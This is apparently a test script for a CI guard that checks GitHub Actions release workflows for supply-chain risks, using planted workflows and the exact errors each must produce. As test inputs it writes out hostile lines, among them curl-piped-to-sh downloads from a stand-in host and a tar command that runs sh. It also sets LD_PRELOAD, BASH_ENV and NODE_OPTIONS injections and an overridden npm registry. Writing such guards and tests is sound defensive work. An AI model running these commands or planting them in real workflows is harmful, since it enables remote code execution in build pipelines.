#!/usr/bin/env bun
// ci: inline (ci.yml)
// scripts/check-release-toolchain.mjs on planted workflows, each in its own scratch repository (with the local
// actions, reusable workflows, scripts and package.json it delegates to): each must give exactly the errors listed
// (by a fragment of each), so a guard that lets everything through, or flags what it shouldn't, can't pass.
//   bun scripts/test-check-release-toolchain.mjs
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { check, reviewKey, STEP_REVIEWED } from "./check-release-toolchain.mjs";
import { nodeStepRun } from "./node-version-step.mjs";

// (one planted step reviewed by its key: no shell line, no working directory, its exact text; the same step edited,
// or with another shell line, is not)
STEP_REVIEWED[reviewKey(undefined, undefined, "for f in a b; do echo $f; done\n")] = "a planted reviewed step";

const NODE = "actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020 # v4.4.0";
const job = (perms, steps, extra = "") => `${perms}${extra}
    runs-on: ubuntu-latest
    steps:
${steps.map((s) => s.replace(/^/gm, "      ")).join("\n")}`;
const wf = (top, jobs) => `name: t
on: push
${top}
jobs:
${Object.entries(jobs).map(([n, j]) => `  ${n}:\n    ${j}`).join("\n")}
`;
const node = (v) => `- uses: ${NODE}\n  with:\n    node-version: ${v}`;
// (the Node version step, then setup-node taking its output)
const nodeStep = (fallback, shell = "bash") => `- id: node\n${shell ? `  shell: ${shell}\n` : ""}  run: |\n${nodeStepRun(fallback).trimEnd().split("\n").map((l) => "    " + l).join("\n")}`;
const nodeOut = `- uses: ${NODE}\n  with:\n    node-version: \${{ steps.node.outputs.node }}`;
const nodeFile = (f) => `- uses: ${NODE}\n  with:\n    node-version-file: ${f}`;
const run = (s, shell) => `- ${shell ? `shell: ${shell}\n  ` : ""}run: |\n${s.split("\n").map((l) => "    " + l).join("\n")}`;
const W = "permissions:\n  contents: write";
const R = "permissions:\n  contents: read";
const composite = (steps) => `name: x\nruns:\n  using: composite\n  steps:\n${steps.map((s) => s.replace(/^/gm, "    ")).join("\n")}\n`;
const DIGEST = "@sha256:" + "a".repeat(64);
// a local action's steps behind if: conditions (s1, s2 and s12, its literal it''s, can be skipped; s3's ||, s4's !, s6's parentheses, s7's ${{ }} inside (a string, so always true), s8's, s9's and s10's non-ASCII (GitHub upper-cases U+017F to S), s11's literal holding && and a comparison's text, s13's chained comparison, s14's property of an input, s15's single comparison with an escaped quote, s16's stray quote, s17's ${{ inside a literal and s18's two expressions in one wrapper (GitHub reads either as a format() string, so true), s19's }}, s20's and s21's ${{ alone in a literal, and s5's == 'true' keep theirs)
const GATED = composite([
  "- if: inputs.release != 'true'\n  shell: bash\n  run: npx s1",
  "- if: ${{ inputs.artifact == 'true' && github.event_name == 'push' }}\n  shell: bash\n  run: npx s2",
  "- if: inputs.release != 'true' && github.ref == 'r' || github.event_name == 'push'\n  shell: bash\n  run: npx s3",
  "- if: \"!github.event.forced && inputs.release != 'true'\"\n  shell: bash\n  run: npx s4",
  "- if: inputs.release != 'true' && contains(github.ref, 'r')\n  shell: bash\n  run: npx s6",
  "- if: inputs.release != 'true' && ${{ github.ref == 'r' }}\n  shell: bash\n  run: npx s7",
  "- if: inputs.mode == 's'\n  shell: bash\n  run: npx s8",
  "- if: inputs.kind == 'x'\n  shell: bash\n  run: npx s9",
  "- if: inputs.mode == '\u017f'\n  shell: bash\n  run: npx s10",
  "- if: \"'p && inputs.release == '' && q' != github.ref\"\n  shell: bash\n  run: npx s11",
  "- if: inputs.mode == 'it''s' && github.ref == 'r'\n  shell: bash\n  run: npx s12",
  "- if: inputs.release == 'false' != 'z'\n  shell: bash\n  run: npx s13",
  "- if: inputs.release.x != 'true'\n  shell: bash\n  run: npx s14",
  "- if: inputs.a == 'x'' && inputs.release != ''true'\n  shell: bash\n  run: npx s15",
  "- if: inputs.release != 'true' && x'\n  shell: bash\n  run: npx s16",
  "- if: inputs.release != 'true' && github.ref != '${{ github.sha }}'\n  shell: bash\n  run: npx s17",
  "- if: ${{ inputs.release != 'true' && 'x }} y ${{ z' }}\n  shell: bash\n  run: npx s18",
  "- if: ${{ inputs.release != 'true' && 'q }} r' }}\n  shell: bash\n  run: npx s19",
  "- if: inputs.release != 'true' && github.ref != 'a ${{ b'\n  shell: bash\n  run: npx s20",
  "- if: ${{ inputs.release != 'true' && 'a ${{ b' }}\n  shell: bash\n  run: npx s21",
  "- if: inputs.mode == 'true'\n  shell: bash\n  run: npx s5",
]);

// [what, workflow, the errors' fragments, other files of the scratch repository]
const cases = [
  ["exact versions in a job that can write: nothing", wf(W, { a: job("", [node('"24.22.3"'), `- uses: pnpm/action-setup@b906affcce14559ad1aafd4ab0e942779e9f58b1 # v4.3.0\n  with:\n    version: "11.29.0"`, run("npm install -g npm@12.2.3\nnpx cowsay@1.6.0 hi\npip install jupyter_client==8.10.0\npip install ./dist/x.whl\npip install --require-hashes --no-deps -r req.txt\nyarn global add z@1.2.3\ndeno run npm:cowsay@1.6.0\necho \"$V ${GITHUB_SHA}\" > /dev/null 2>&1 && echo x >> \"$GITHUB_OUTPUT\" && cat < in.txt | grep -q 1 || exit 1\n# a comment: npm install -g npm@latest\npnpm install --frozen-lockfile\nnpm ci")]) }), []],
  // (node-version-file: only .node-version, holding one exact X.Y.Z line; not both inputs)
  ["node-version-file: .node-version, one exact line: nothing", wf(W, { a: job("", [nodeFile(".node-version")]) }), [], { ".node-version": "24.21.0\n" }],
  ["node-version-file: .node-version without its newline: nothing", wf(W, { a: job("", [nodeFile(".node-version")]) }), [], { ".node-version": "24.21.0" }],
  ["node-version-file: .node-version holding a major only", wf(W, { a: job("", [nodeFile(".node-version")]) }), ['.node-version: "24\\n" is not one exact X.Y.Z line'], { ".node-version": "24\n" }],
  ["node-version-file: .node-version holding two lines", wf(W, { a: job("", [nodeFile(".node-version")]) }), ["is not one exact X.Y.Z line"], { ".node-version": "24.21.0\n24.22.3\n" }],
  ["node-version-file: no .node-version", wf(W, { a: job("", [nodeFile(".node-version")]) }), [".node-version: no such file"]],
  ["node-version-file: another file", wf(W, { a: job("", [nodeFile("package.json")]) }), ['node-version-file "package.json" isn\'t .node-version'], { "package.json": "{}\n" }],
  ["node-version and node-version-file both", wf(W, { a: job("", [`- uses: ${NODE}\n  with:\n    node-version: "24.21.0"\n    node-version-file: .node-version`]) }), ["names both node-version and node-version-file"], { ".node-version": "24.21.0\n" }],
  // (node-version from the Node version step: only after that step, exactly as reviewed, its fallback .node-version's)
  ["the Node version step, then its output: nothing", wf(W, { a: job("", [nodeStep("24.21.0"), nodeOut]) }), [], { ".node-version": "24.21.0\n" }],
  ["its output with no Node version step", wf(W, { a: job("", [nodeOut]) }), ["no earlier Node version step"], { ".node-version": "24.21.0\n" }],
  ["a Node version step whose fallback isn't .node-version's", wf(W, { a: job("", [nodeStep("24.22.3"), nodeOut]) }), ["outside the guard's grammar", "no earlier Node version step"], { ".node-version": "24.21.0\n" }],
  ["a Node version step in another shell", wf(W, { a: job("", [nodeStep("24.21.0", ""), nodeOut]) }), ["outside the guard's grammar", "no earlier Node version step"], { ".node-version": "24.21.0\n" }],
  ["the Node version step's output with no .node-version", wf(W, { a: job("", [nodeStep("24.21.0"), nodeOut]) }), ["outside the guard's grammar", "isn't there"]],
  ["a read-only workflow: not checked", wf(R, { a: job("", [node("24"), run("npm install -g npm@latest")]) }), []],
  ["a job's own read-only permissions win over the workflow's write", wf(W, { a: job("permissions:\n      contents: read", [node("24")]) }), []],
  ["a job's own write wins over the workflow's read", wf(R, { a: job("permissions:\n      id-token: write", [node("24")]) }), ["node-version 24 is not an exact"]],
  ["no permissions at either level: the repository's default, so checked", wf("", { a: job("", [node('"24"')]) }), ['node-version "24" is not an exact']],
  ["write-all", wf("permissions: write-all", { a: job("", [node("lts/*")]) }), ['"lts/*" is not an exact']],
  ["a matrix version", wf(W, { a: job("", [node("${{ matrix.node }}")]) }), ["is not an exact"]],
  ["a range and a missing version input", wf(W, { a: job("", [`- uses: denoland/setup-deno@22d081ff2d3a40755e97629de92e3bcbfa7cf2ed # v2.0.5\n  with:\n    deno-version: v2.x`, `- uses: oven-sh/setup-bun@0c5077e51419868618aeaa5fe8019c62421857d6 # v2.2.0\n  with:\n    no-cache: "true"`]) }), ['deno-version "v2.x" is not an exact', "oven-sh/setup-bun without bun-version"]],
  ["Actions caches restored in a job that can write; the same in a read-only job: nothing", wf(W, { a: job("", [`- uses: ${NODE}\n  with:\n    node-version: "24.22.3"\n    cache: pnpm`, `- uses: oven-sh/setup-bun@0c5077e51419868618aeaa5fe8019c62421857d6 # v2.2.0\n  with:\n    bun-version: "1.4.4"`, `- uses: actions/setup-go@0000000000000000000000000000000000000000 # v5.0.0\n  with:\n    go-version: "1.25.4"`, `- uses: actions/cache@0000000000000000000000000000000000000000 # v4.2.0\n  with:\n    path: x\n    key: k`, `- uses: actions/cache/restore@0000000000000000000000000000000000000000 # v4.2.0\n  with:\n    path: x\n    key: k`]), b: job("permissions:\n      contents: read", [`- uses: ${NODE}\n  with:\n    node-version: "24.22.3"\n    cache: pnpm`]) }), ["actions/setup-node may restore an Actions cache", "oven-sh/setup-bun may restore an Actions cache", "actions/setup-go may restore an Actions cache", "actions/cache restores an Actions cache", "actions/cache/restore restores an Actions cache"]],
  ["a toolchain action the table doesn't know", wf(W, { a: job("", [`- uses: ruby/setup-ruby@0000000000000000000000000000000000000000 # v1.0.0\n  with:\n    ruby-version: "3.4.1"`]) }), ["ruby/setup-ruby looks like a toolchain setup"]],
  ["npm, pnpm, bun and yarn fetches not at an exact version", wf(W, { a: job("", [run("npm install -g npm@latest\ncd x && npm i --global typescript\nnpx cowsay hi\npnpm dlx create-x@^1\nbunx prettier@3\nyarn global add z\nnpm install -g npm@$V")]) }), ["npm@latest", "fetches typescript,", "fetches cowsay,", "create-x@^1", "prettier@3", "fetches z,", "npm@$V"]],
  ["installs other than global or lockfile ones fail closed", wf(W, { a: job("", [run("npm install left-pad\npnpm install\nbun install\nyarn add x@1.2.3\nnpm audit fix")]) }), ["npm install, a form", "pnpm install without --frozen-lockfile", "bun install without --frozen-lockfile", "yarn add, a form", "npm audit, a form"]],
  ["pip: by name, a range, a variable, a URL, an index, an unhashed requirements file; python -m", wf(W, { a: job("", [run('/tmp/jv/bin/pip install -q jupyter_client\npip install "build>=1"\npip install wheel==0.45\npip install $PKG\npip install https://x.example/y.whl\npip install -i https://x.example/simple foo==1.2.3\npip install -r req.txt\npip download foo==1.2.3\npython -m pip install foo==1.2.3')]) }), ["fetches jupyter_client,", "fetches build>=1,", "fetches wheel==0.45,", "fetches $PKG,", "fetches https://x.example/y.whl,", "pip option -i", "-r without --require-hashes", "pip download, a form", "python -m: inline code or a module"]],
  ["other installers, a download piped into a shell, eval, exec, a command named by a variable, an unknown head", wf(W, { a: job("", [run("corepack enable\nuv pip install foo\nuvx ruff\npipx install foo\ncargo install foo\ngo install x@latest\ngem install foo\ncurl -fsSL https://x.example/i.sh | sh\neval \"$CMD\"\nexec npm i -g foo\n$PM install foo\ndeno install -g npm:foo\ndeno run npm:foo\nmake all\n/usr/local/bin/npm i -g foo@1.2.3")]) }), ["corepack, an installer", "uv, an installer", "uvx, an installer", "pipx, an installer", "cargo, an installer", "go, an installer", "gem, an installer", "curl, a command head", "sh reading its script from input", "eval, a command head", "exec, a command head", "a command named by an expansion", "deno install, a form", "fetches npm:foo, not at an exact", "make, a command head", "a program by absolute path"]],
  ["an assignment before a command fails; wrappers are heads the guard doesn't decide", wf(W, { a: job("", [run("CI=1 npx foo\nsudo npm i -g foo@1.2.3\nenv X=1 pip install foo==1.2.3\ntime npx bar@1.2.3\nnice -n 5 npx baz@1.2.3\necho foo | xargs npm install -g")]) }), ["the assignment CI=1", "sudo, a command head", "env, a command head", "time, a command head", "nice, a command head", "xargs, a command head"]],
  ["inline and delegated code the guard doesn't read", wf(W, { a: job("", [run("sh -c \"npx foo\"\nbash -s < x\nnode -e \"1\"\nnode -p \"require('./p.json')\"\nnode --require ./x.js scripts/y.mjs\npython3 -c \"print(1)\"\npython3 -m http.server\npnpm exec foo\nnpm exec foo@1.2.3")]) }), ["sh -c: inline code", "bash -s: inline code", "node -e: inline", "node -p: inline", "node --require: inline", "python -c: inline", "python -m: inline", "pnpm exec, a form", "npm exec, a form"]],
  ["outside the grammar: each fails the whole step", wf(W, { a: job("", [run("a=1; echo $a"), run("cat <<EOF\nnpm i -g foo\nEOF"), run("echo a \\\n  b"), run("echo \"unterminated"), run("v=$(npm i -g x)"), run("echo `id`"), run("(cd x && ls)"), run("if true; then echo; fi"), run("echo ${V:-x}"), run("ls &"), run("echo x |"), run("diff <(ls) x")]) }), ['";"', "a heredoc", "a backslash continuation", "an unterminated quote", 'the expansion "$(n"', "a backquote", '"("', '";"', 'the expansion "${V"', '"&"', "no command after it", "a process substitution"]],
  ["a reviewed step by its key, and the same step edited, or with another shell line", wf(W, { a: job("", [run("for f in a b; do echo $f; done"), run("for f in a b c; do echo $f; done"), run("for f in a b; do echo $f; done", "bash -e {0}")]) }), ["outside the guard's grammar", "outside the guard's grammar"]],
  ["shell lines other than bash, sh and GitHub's own forms, and a working-directory: only by STEP_REVIEWED", wf(W, { a: job("", [run("echo ok", "bash --noprofile --norc -eo pipefail {0}"), run("echo x", "bash --rcfile ./x.sh {0}"), "- working-directory: sub\n  run: echo x"]), b: `defaults:\n      run:\n        shell: bash -c "curl -s https://x.example | sh; bash {0}"\n    ${job("", [run("echo x")])}` }), ["the shell line \"bash --rcfile ./x.sh {0}\"", "a working-directory (sub)", "the shell line \"bash -c"]],
  ["one depth limit at every recursive entry: actions, scripts, package.json scripts", wf(W, { a: job("", ["- uses: ./.github/actions/a1", run("bash scripts/s1.sh\npnpm run loop")]) }), ["nested past the guard's depth", "nested past the guard's depth", "nested past the guard's depth"],
    { ...Object.fromEntries([1, 2, 3, 4, 5, 6, 7, 8].map((n) => [`.github/actions/a${n}/action.yml`, composite([`- uses: ./.github/actions/a${n + 1}`])])), ...Object.fromEntries([1, 2, 3, 4, 5, 6, 7, 8].map((n) => [`scripts/s${n}.sh`, `bash scripts/s${n + 1}.sh\n`])), "package.json": JSON.stringify({ scripts: { loop: "pnpm run loop" } }) }],
  ["quoted text isn't a command", wf(W, { a: job("", [run("echo \"npm install -g foo && npx bar\"\necho 'eval $(x)'")]) }), []],
  ["a local composite action, read under the caller's permissions", wf(W, { a: job("", ["- uses: ./.github/actions/tools"]) }), ['node-version "24" is not an exact', "fetches typescript,"],
    { ".github/actions/tools/action.yml": composite([node('"24"'), "- shell: bash\n  run: npm i -g typescript"]) }],
  ["a local action nested in a local action", wf(W, { a: job("", ["- uses: ./.github/actions/outer"]) }), ["fetches inner,"],
    { ".github/actions/outer/action.yml": composite(["- uses: ./.github/actions/inner"]), ".github/actions/inner/action.yml": composite(["- shell: bash\n  run: npx inner"]) }],
  ["a local action that isn't there, and one that isn't composite", wf(W, { a: job("", ["- uses: ./.github/actions/missing", "- uses: ./.github/actions/js"]) }), ["has no action.yml", "isn't composite"],
    { ".github/actions/js/action.yml": "name: js\nruns:\n  using: node20\n  main: index.js\n" }],
  ["a local reusable workflow, checked under the caller's permissions; a remote one fails", wf(W, { a: `uses: ./.github/workflows/called.yml`, b: `uses: someone/repo/.github/workflows/x.yml@0000000000000000000000000000000000000000` }), ["fetches called,", "a remote reusable workflow"],
    { ".github/workflows/called.yml": wf("on: workflow_call", { c: job("", [run("npx called")]) }).replace("on: push\n", "") }],
  ["delegated: a repo shell script is read, a script outside REVIEWED fails, a REVIEWED one that names an installer fails, a package.json script is read", wf(W, { a: job("", [run("bash scripts/setup.sh\nnode scripts/unknown.mjs\nnode scripts/build-cli.mjs\npnpm run build\n./scripts/direct.sh\nnode scripts/missing.mjs\nbuild/cli/x --licenses")]) }), ["fetches fromsh,", "isn't in the guard's REVIEWED list", "REVIEWED but now names an installer", "fetches fromjson,", "fetches direct,", "isn't a repo file"],
    { "scripts/setup.sh": "npx fromsh\n", "scripts/unknown.mjs": "console.log(1)\n", "scripts/build-cli.mjs": 'execFileSync("npm", ["install", "x"])\n', "package.json": JSON.stringify({ scripts: { build: "echo build && npx fromjson" } }), "scripts/direct.sh": "npx direct\n" }],
  ["container and service images by digest", wf(W, { a: job("", [run("true")], "\n    container: node:24\n    services:\n      db:\n        image: postgres:17\n      ok:\n        image: redis" + DIGEST) }), ['container image "node:24"', 'service db image "postgres:17"']],
  ["downloads, uploads and file writes are only by STEP_REVIEWED: their commands aren't heads, a redirection writes only to the run's outputs", wf(W, { a: job("", [run("git clone https://x.example/r\ngh api repos/x\ncurl -o x https://x.example/x\nwget https://x.example/x\naws s3 cp a s3://b/a\ntar xf a.tar --to-command=sh\ncp a b\nchmod +x b\nunzip a.zip\necho x > run.sh\necho NODE_OPTIONS=--require=./x >> \"$GITHUB_ENV\"\necho /tmp/bin >> $GITHUB_PATH\nsort -o \"$GITHUB_ENV\" env.txt\nuniq vars.txt \"$GITHUB_PATH\"\ntsc -p .")]) }), ["sort, a command head", "uniq, a command head", "tsc, a command head", "git, a command head", "gh, a command head", "curl, a command head", "wget, a command head", "aws, a command head", "tar, a command head", "cp, a command head", "chmod, a command head", "unzip, a command head", "a redirection to run.sh", "a redirection to $GITHUB_ENV", "a redirection to $GITHUB_PATH"]],
  ["redirections on every command, cd included; no assignment, export, set or printf", wf(W, { a: job("", [run("cd x > out.txt\nX=1 > run.sh\nGITHUB_OUTPUT=run.sh\nexport GITHUB_STEP_SUMMARY=run.sh\nPATH=/tmp/bin npm ci\nPERL5OPT=-Mx sha256sum a\nexport $N=1\nprintf \"$F\" x\nset -a\nV=$X npm ci")]) }), ["a redirection to out.txt", "a redirection to run.sh", "the assignment X=1", "the assignment GITHUB_OUTPUT=run.sh", "export, a command head", "the assignment PATH=/tmp/bin", "the assignment PERL5OPT=-Mx", "export, a command head", "printf, a command head", "set, a command head", "the assignment V=$X"]],
  ["date can set the clock and diff --paginate runs pr: neither is a plain command", wf(W, { a: job("", [run("date -s 2020-01-01\ndiff --paginate a b\nshasum a")]) }), ["date, a command head", "diff, a command head", "shasum, a command head"]],
  ["test and [ evaluate array subscripts as arithmetic, and df --sync flushes writes: none is a plain command", wf(W, { a: job("", [run("test -v 'a[i=1]'\n[ -v 'a[i=1]' ]\ndf --sync")]) }), ["test, a command head", "[, a command head", "df, a command head"]],
  ["env: names at every level are reviewed; values are free", wf(W + "\nenv:\n  UNKNOWN_X: 1", { a: job("", ["- env:\n    NODE_OPTIONS: --require=./x.js\n  run: echo x", "- env:\n    GH_TOKEN: ${{ github.token }}\n  run: echo ok", "- uses: ./.github/actions/e"], "\n    env:\n      BASH_ENV: ./x.sh\n    container:\n      image: node" + DIGEST + "\n      env:\n        npm_config_registry: https://x.example") }), ["env: sets UNKNOWN_X", "env: sets BASH_ENV", "env: sets npm_config_registry", "env: sets NODE_OPTIONS", "env: sets LD_PRELOAD"],
    { ".github/actions/e/action.yml": composite(["- shell: bash\n  env:\n    LD_PRELOAD: ./x.so\n  run: echo x"]) }],
  ["a read-only job's env: isn't checked", wf(R, { a: job("", [run("echo x")], "\n    env:\n      BASH_ENV: ./x.sh") }), []],
  ["a local action's step is skipped only by an && chain with an inputs term the caller's literal makes false (compared without case)", wf(W, { a: job("", ["- uses: ./.github/actions/g\n  with:\n    release: \"TRUE\"\n    artifact: \"false\"\n    mode: \"True\""]) }), ["fetches s3,", "fetches s4,", "fetches s5,", "fetches s6,", "fetches s7,", "fetches s9,", "fetches s10,", "fetches s11,", "fetches s13,", "fetches s14,", "fetches s15,", "fetches s16,", "fetches s17,", "fetches s18,", "fetches s19,", "fetches s20,", "fetches s21,"], { ".github/actions/g/action.yml": GATED }],
  ["...never by an input the caller leaves to its default, passes as an expression, or names twice", wf(W, { a: job("", ["- uses: ./.github/actions/g\n  with:\n    release: \"true\"\n    Release: \"false\"\n    artifact: ${{ github.event_name }}", "- uses: ./.github/actions/g"]) }), ["fetches s1,", "fetches s2,", "fetches s3,", "fetches s4,", "fetches s5,", "fetches s6,", "fetches s7,", "fetches s8,", "fetches s9,", "fetches s10,", "fetches s11,", "fetches s13,", "fetches s14,", "fetches s15,", "fetches s16,", "fetches s17,", "fetches s18,", "fetches s19,", "fetches s20,", "fetches s21,", "fetches s12,", "fetches s1,", "fetches s2,", "fetches s3,", "fetches s4,", "fetches s5,", "fetches s6,", "fetches s7,", "fetches s8,", "fetches s9,", "fetches s10,", "fetches s11,", "fetches s13,", "fetches s14,", "fetches s15,", "fetches s16,", "fetches s17,", "fetches s18,", "fetches s19,", "fetches s20,", "fetches s21,", "fetches s12,"], { ".github/actions/g/action.yml": GATED }],
  ["...nor by a value or a caller's input name outside ASCII, where JavaScript's case fold isn't GitHub's", wf(W, { a: job("", ["- uses: ./.github/actions/g\n  with:\n    mode: \"\u017f\"", "- uses: ./.github/actions/g\n  with:\n    release: \"true\"\n    kind: \"y\"\n    rel\u017fase: \"x\"", "- uses: ./.github/actions/g\n  with:\n    mode: \"s\"", "- uses: ./.github/actions/g\n  with:\n    mode: \"IT'S\""]) }), ["fetches s1,", "fetches s2,", "fetches s3,", "fetches s4,", "fetches s6,", "fetches s7,", "fetches s9,", "fetches s10,", "fetches s11,", "fetches s13,", "fetches s14,", "fetches s15,", "fetches s16,", "fetches s17,", "fetches s18,", "fetches s19,", "fetches s20,", "fetches s21,", "fetches s12,", "fetches s1,", "fetches s2,", "fetches s3,", "fetches s4,", "fetches s6,", "fetches s7,", "fetches s8,", "fetches s9,", "fetches s10,", "fetches s11,", "fetches s13,", "fetches s14,", "fetches s15,", "fetches s16,", "fetches s17,", "fetches s18,", "fetches s19,", "fetches s20,", "fetches s21,", "fetches s1,", "fetches s2,", "fetches s3,", "fetches s4,", "fetches s5,", "fetches s6,", "fetches s7,", "fetches s8,", "fetches s9,", "fetches s10,", "fetches s11,", "fetches s13,", "fetches s14,", "fetches s15,", "fetches s16,", "fetches s17,", "fetches s18,", "fetches s19,", "fetches s20,", "fetches s21,", "fetches s12,", "fetches s1,", "fetches s2,", "fetches s3,", "fetches s4,", "fetches s5,", "fetches s6,", "fetches s7,", "fetches s8,", "fetches s9,", "fetches s10,", "fetches s11,", "fetches s13,", "fetches s14,", "fetches s15,", "fetches s16,", "fetches s17,", "fetches s18,", "fetches s19,", "fetches s20,", "fetches s21,", "fetches s12,"], { ".github/actions/g/action.yml": GATED }],
  ["a pwsh step: only by STEP_REVIEWED", wf(W, { a: job("", [run("$fails = 0\nNew-Item -ItemType Directory x", "pwsh")]) }), ["a pwsh step, which the guard doesn't parse"]],
];

let failures = 0;
cases.forEach(([what, text, want, files = {}], i) => {
  const root = mkdtempSync(join(tmpdir(), "release-toolchain-"));
  try {
    for (const [p, body] of Object.entries(files)) {
      mkdirSync(join(root, dirname(p)), { recursive: true });
      writeFileSync(join(root, p), body);
    }
    const f = join(root, ".github/workflows", `t${i}.yml`);
    mkdirSync(dirname(f), { recursive: true });
    writeFileSync(f, text);
    const { errors } = check([f], { root });
    const left = errors.slice();
    const ok = want.every((w) => {
      const k = left.findIndex((e) => e.includes(w));
      return k >= 0 && left.splice(k, 1);
    }) && left.length === 0;
    if (!ok) failures++;
    console.log(`${ok ? "ok  " : "FAIL"} ${what}${ok ? "" : `\n  want ${JSON.stringify(want)}\n  got  ${JSON.stringify(errors, null, 1)}`}`);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});
console.log(failures ? `${failures} failed` : "all passed");
process.exit(failures ? 1 : 0);
